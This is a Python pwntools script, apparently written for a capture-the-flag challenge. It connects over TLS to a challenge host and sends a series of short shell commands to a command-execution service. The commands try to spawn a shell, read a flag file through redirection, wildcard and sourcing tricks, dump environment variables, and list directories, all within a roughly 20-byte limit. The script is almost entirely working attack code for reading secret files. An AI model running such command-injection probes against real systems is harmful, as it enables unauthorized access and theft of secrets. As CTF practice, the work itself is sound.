#!/usr/bin/env python3
from pwn import *
import ssl
import socket

context.log_level = 'warn'

HOST = '58fbf0ab4786d7a6.chal.ctf.ae'
PORT = 443

def exec_cmd(cmd):
    print(f"\n[*] Command: {repr(cmd)} ({len(cmd)} bytes)")
    
    context_ssl = ssl.create_default_context()
    context_ssl.check_hostname = False
    context_ssl.verify_mode = ssl.CERT_NONE
    
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(3)
    sock.connect((HOST, PORT))
    
    ssl_sock = context_ssl.wrap_socket(sock, server_hostname=HOST)
    
    welcome = ssl_sock.recv(4096)
    ssl_sock.send(cmd)
    
    all_data = b""
    try:
        while True:
            data = ssl_sock.recv(4096)
            if not data:
                break
            all_data += data
    except:
        pass
    
    if all_data and len(all_data) > 100:
        print(f"    [+] Got {len(all_data)} bytes:")
        print(all_data.decode('latin-1', errors='ignore'))
    
    ssl_sock.close()
    return all_data

print("="*60)
print("Creative command approaches")
print("="*60)

# Try sourcing or executing files that might exist
commands = [
    b"sh\n",                    # Get shell (2 bytes + newline)
    b"bash\n",                  # Try bash (4 bytes)
    b"/bin/sh\n",               # Full path (8 bytes)
    b". /flag\n",               # Try to source flag (8 bytes)
    b". flag\n",                # Source flag in current dir (7 bytes)
    b"cat<flag\n",              # Cat without space (10 bytes)
    b"cat<f*\n",                # Cat with wildcard (8 bytes)
    b"<flag cat\n",             # Redirect then cat (11 bytes)
    b"cd /;cat flag\n",         # Change dir and cat (15 bytes - too long)
    b"cat /flag\n",             # Try /flag (10 bytes)
    b"cat /*flag*\n",           # Wildcard in root (13 bytes)
    b"find / -name flag\n",     # Find flag (19 bytes)
    b"grep -r flag .\n",        # Search for flag (15 bytes)
    b"ls -la\n",                # List all (7 bytes)
    b"env\n",                   # Check environment (4 bytes)
    b"printenv\n",              # Print env (9 bytes)
    b"echo $FLAG\n",            # Try env var (11 bytes)
    b"id\n",                    # Check user (3 bytes)
    b"whoami\n",                # Who am I (7 bytes)
    b"/bin/cat flag\n",         # Full path cat (14 bytes)
    b"strings flag\n",          # Strings command (14 bytes)
    b"xxd flag\n",              # Hex dump (9 bytes)
    b"od flag\n",               # Octal dump (8 bytes)
]

for cmd in commands:
    if len(cmd) <= 21:  # 20 + newline
        exec_cmd(cmd)

print("\n" + "="*60)
print("Trying to chain commands or use pipes")
print("="*60)

# Commands with pipes/redirects (within 20 bytes)
pipe_cmds = [
    b"cat flag\n",              # Simple cat (9 bytes)
    b"cat f*\n",                # Wildcard (7 bytes)
    b"cat *\n",                 # All files (6 bytes)
    b"head *\n",                # Head all (7 bytes)
    b"tail *\n",                # Tail all (7 bytes)
    b"more *\n",                # More all (7 bytes)
    b"less *\n",                # Less all (7 bytes)
]

for cmd in pipe_cmds:
    exec_cmd(cmd)

print("\n" + "="*60)
print("Trying other file locations")
print("="*60)

locations = [
    b"cat /tmp/flag\n",         # 14 bytes
    b"cat ~/flag\n",            # 11 bytes
    b"cat ../flag\n",           # 12 bytes
    b"ls /\n",                  # 5 bytes
    b"ls /tmp\n",               # 9 bytes
    b"ls ~\n",                  # 5 bytes
]

for cmd in locations:
    if len(cmd) <= 21:
        exec_cmd(cmd)
